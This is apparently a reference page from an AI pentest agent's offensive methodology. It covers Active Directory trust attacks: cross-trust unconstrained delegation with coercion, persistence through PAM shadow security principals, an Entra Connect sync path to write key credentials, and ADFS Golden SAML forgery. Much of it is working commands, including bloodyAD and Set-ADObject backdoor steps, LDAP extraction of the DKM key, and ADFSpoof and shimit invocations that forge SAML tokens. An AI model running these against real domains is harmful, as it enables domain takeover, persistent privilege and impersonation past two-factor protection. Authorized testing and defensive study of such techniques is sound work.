# AD Trusts — Cross-Trust Delegation, PAM & ADFS

## Unconstrained delegation abuse across trusts

Abusing KUD across a trust needs **TGT delegation enabled** on the trust and Selective
Authentication not blocking it; a two-way trust between compromised (A) and target (B) is the
ideal setup (B→A to coerce, A→B to receive). By default every DC is configured for
unconstrained delegation.

```
1. Coerce authentication (PrinterBug, PetitPotam, ShadowCoerce, DFSCoerce,
   etc.) from a high-value target (e.g. the trusting domain's DC) toward an
   account you control that's configured for unconstrained delegation.
2. Extract the TGT delegated into the service ticket that target used to
   authenticate to your KUD account.
3. Pass-the-ticket with the extracted TGT to act as that target against
   trusting-domain resources (e.g. DCSync).
```

Full delegation mechanics live in `references/kerberos-delegation.md`, coercion primitives in
`references/relay-lateral-movement.md`, pass-the-ticket in `references/persistence-tickets.md` § Forged Tickets.

## PAM trust abuse

Microsoft Identity Manager (MIM) Privileged Access Management, introduced
with Server 2016, lets a **Bastion Forest** (Red Forest / ESAE) manage an
existing **Production Forest** via a one-way PAM trust, without touching
group memberships or ACLs in the production forest. It works through
**Shadow Security Principals** in the Bastion Forest, each mapped (via
`msDS-ShadowPrincipalSid`) to a high-privilege SID (e.g. Domain/Enterprise
Admins) in the production forest; Bastion-forest users added as members of
a shadow principal inherit that group's privilege in the production forest
without ever being added to it directly.

**Default PAM trust setup** (recognizing one in the wild):

```powershell
# on our forest
netdom trust lab.local /domain:bastion.local /ForestTransitive:Yes
netdom trust lab.local /domain:bastion.local /EnableSIDHistory:Yes
netdom trust lab.local /domain:bastion.local /EnablePIMTrust:Yes
netdom trust lab.local /domain:bastion.local /Quarantine:No
# on the bastion
netdom trust bastion.local /domain:lab.local /ForestTransitive:Yes
```

**Enumerate:**

```powershell
# TRUST_ATTRIBUTE_PIM_TRUST (0x400) flag set = this forest is managed by a bastion
Get-ADTrust -Filter {(ForestTransitive -eq $True) -and (SIDFilteringQuarantined -eq $False)}

# Enumerate Shadow Security Principals directly
Get-ADObject -SearchBase ("CN=Shadow Principal Configuration,CN=Services," + (Get-ADRootDSE).configurationNamingContext) `
  -Filter * -Properties * | select Name,member,msDS-ShadowPrincipalSid | fl
```

Objects of interest live under
`CN=Shadow Principal Configuration,CN=Services,CN=Configuration,<forest>`:
`name` (shadow principal name), `member` (Bastion-forest principals mapped
to it), `msDS-ShadowPrincipalSid` (the production-forest SID whose
privileges get granted).

**Compromise path**: a foothold in the Bastion forest (via a Shadow Principal-mapped account's
own access surface, or SID history on a compatible trust) inherits production-forest privilege
automatically — no group-membership changes on the production side.

**Persistence** (adding a controlled account to a shadow principal — see also
`references/persistence.md`):

```bash
bloodyAD --host <DC_IP> -u john.doe -p 'Password123!' -d bloody add groupMember \
  'CN=forest-ShadowEnterpriseAdmin,CN=Shadow Principal Configuration,CN=Services,CN=Configuration,DC=domain,DC=local' Administrator
```

```powershell
Set-ADObject -Identity "CN=forest-ShadowEnterpriseAdmin,CN=Shadow Principal Configuration,CN=Services,CN=Configuration,DC=domain,DC=local" `
  -Add @{'member'="CN=Administrator,CN=Users,DC=domain,DC=local"}
```

## Entra Connect: one domain's sync account reaches another domain

**Assumption:** domains that share only an Entra tenant have no path between them, and an
object filtered out of synchronisation cannot be touched from the cloud. Outbound filtering stops
provisioning to Entra; the connector still joins the object in the sync engine. With the sync
account or server of one domain, create an Entra user whose `sourceAnchor` matches a filtered or
partly synced account of **another** domain, register a Windows Hello for Business key on that Entra
user, and the next cycle writes `msDS-KeyCredentialLink` on the on-prem account: PKINIT as it.

**Signal:** `MSOL_*` accounts from several domains, `AAD_*` or filtered objects, one tenant over
more than one domain. **Test** (read-only): which objects each connector filters, and whether the
target inherits permissions; an `adminCount=1` account or one with inheritance off is not reached.
**Proof:** creates a tenant user and changes a real account (`state-change`, tenant in scope): else
report the preconditions. **Not it:** password hash sync alone.

The rest of the sync engine (connector credentials, writeback, PTA) and Seamless SSO, where a synced
user's own credential is a cloud sign-in once `AZUREADSSOACC$` exists:
`skill_ref('cloud-azure-methodology', 'hybrid-sync-auth-paths')`.

## ADFS/federation trust abuse

**Relying-party trust enumeration:**

```powershell
Get-AdfsRelyingPartyTrust     # look specifically at IssuanceAuthorizationRules
```

**DKM (Distributed Key Manager) master key** — stored in the `thumbnailPhoto` attribute of an
AD contact object under `CN=ADFS,CN=Microsoft,CN=Program Data,<domain>`:

```powershell
$key = (Get-ADObject -filter 'ObjectClass -eq "Contact" -and name -ne "CryptoPolicy"' `
  -SearchBase "CN=ADFS,CN=Microsoft,CN=Program Data,DC=domain,DC=local" -Properties thumbnailPhoto).thumbnailPhoto
[System.BitConverter]::ToString($key)
```

```bash
ldapsearch -x -H ldap://DC.domain.local -b "CN=ADFS,CN=Microsoft,CN=Program Data,DC=DOMAIN,DC=LOCAL" \
  -D "adfs-svc-account@domain.local" -W -s sub "(&(objectClass=contact)(!(name=CryptoPolicy)))" thumbnailPhoto
```

There can be multiple master keys in the container — try all of them if the
first doesn't produce a valid Golden SAML.

**Golden SAML** — forge a SAML response impersonating any user to any relying party. Works even
against 2FA-protected SPs; the signing key doesn't auto-rotate and a password change doesn't
invalidate a forged assertion.

Requirements: the ADFS service account context (or equivalent read access),
and the signing private key (PFX + decryption password, derived from the
DKM key).

```powershell
# 1. Automated extraction — run as the ADFS service account, queries the
#    Windows Internal DB over \\.\pipe\MICROSOFT##WID\tsql\query
# (mandiant/ADFSDump)

# 2. Convert extracted material to binary
echo AAAAAQAAAAAEE[...]Qla6 | base64 -d > EncryptedPfx.bin
echo f7404c7f[...]aabd8b | xxd -r -p > dkmKey.bin
```

Manual path if ADFSDump isn't usable — `Get-AdfsProperties` for the WID
path, `Get-AdfsRelyingPartyTrust` for RP trusts, then pull
`ServiceSettingsData` from `AdfsConfigurationV3.IdentityServerPolicy.
ServiceSettings` via a SQL client against the WID, and the DKM key from
`thumbnailPhoto` as shown above.

```bash
# ADFSpoof is not in the image: operator-provisioned
python ADFSpoof.py -b EncryptedPfx.bin DkmKey.bin -s adfs.pentest.lab saml2 \
  --endpoint https://www.contoso.com/adfs/ls/SamlResponseServlet \
  --nameidformat urn:oasis:names:tc:SAML:2.0:nameid-format:transient \
  --nameid 'PENTEST\administrator' --rpidentifier Supervision \
  --assertions '<Attribute Name="http://schemas.microsoft.com/ws/2008/06/identity/claims/windowsaccountname"><AttributeValue>PENTEST\administrator</AttributeValue></Attribute>'

# Office 365 relying party needs --upn and --objectguid instead
python3 ADFSpoof.py -b adfs.bin adfs.key -s sts.domain.local o365 --upn user@domain.local --objectguid 712D7BFAE0EB79842D878B8EEEE239D1
```

For any other relying party: authenticate normally with a known account,
capture the resulting SAML assertion's attribute format, and replicate it
in the forged token. **Sync clocks** between the forging host and the ADFS
server — SAML assertions carry tight time-validity windows.

Also: **WhiskeySAML** (remote config extraction + Golden SAML), **shimit** (turnkey Golden SAML
CLI) — neither in the image (operator-provisioned):

```bash
python ./shimit.py -idp http://adfs.domain.local/adfs/services/trust -pk key -c cert.pem \
  -u domain\admin -n admin@domain.com -r ADFS-admin -r ADFS-monitor -id REDACTED
```

## Next steps

- Trust mapping via `Get-NetDomainTrust`/`Get-ADTrust` → `references/trusts.md` § Trust enumeration; BloodHound → `references/recon-bloodhound.md`
- Forest-wide ADCS (ESC8/ESC11 pivoting through a trust) → `skill_ref('adcs-methodology', 'adcs-relay-forgery')`
- Referral/golden ticket mechanics → `references/trusts.md` § Inter-realm ticket abuse; delegation → `references/kerberos-delegation.md`; PtT → `references/persistence-tickets.md`
- Dumping krbtgt (DCSync, NTDS.dit) → `references/credential-access-ntds.md`; inter-realm trust keys (LSA) → `references/trusts.md` § Inter-realm ticket abuse
- Coercion/relay feeding cross-trust delegation → `references/relay-lateral-movement.md`; GPO abuse in the second domain → `references/gpo-abuse.md`
- Durable sIDHistory injection → `references/persistence-skeleton-sid.md`; Shadow Security Principal backdoors → `references/persistence.md`
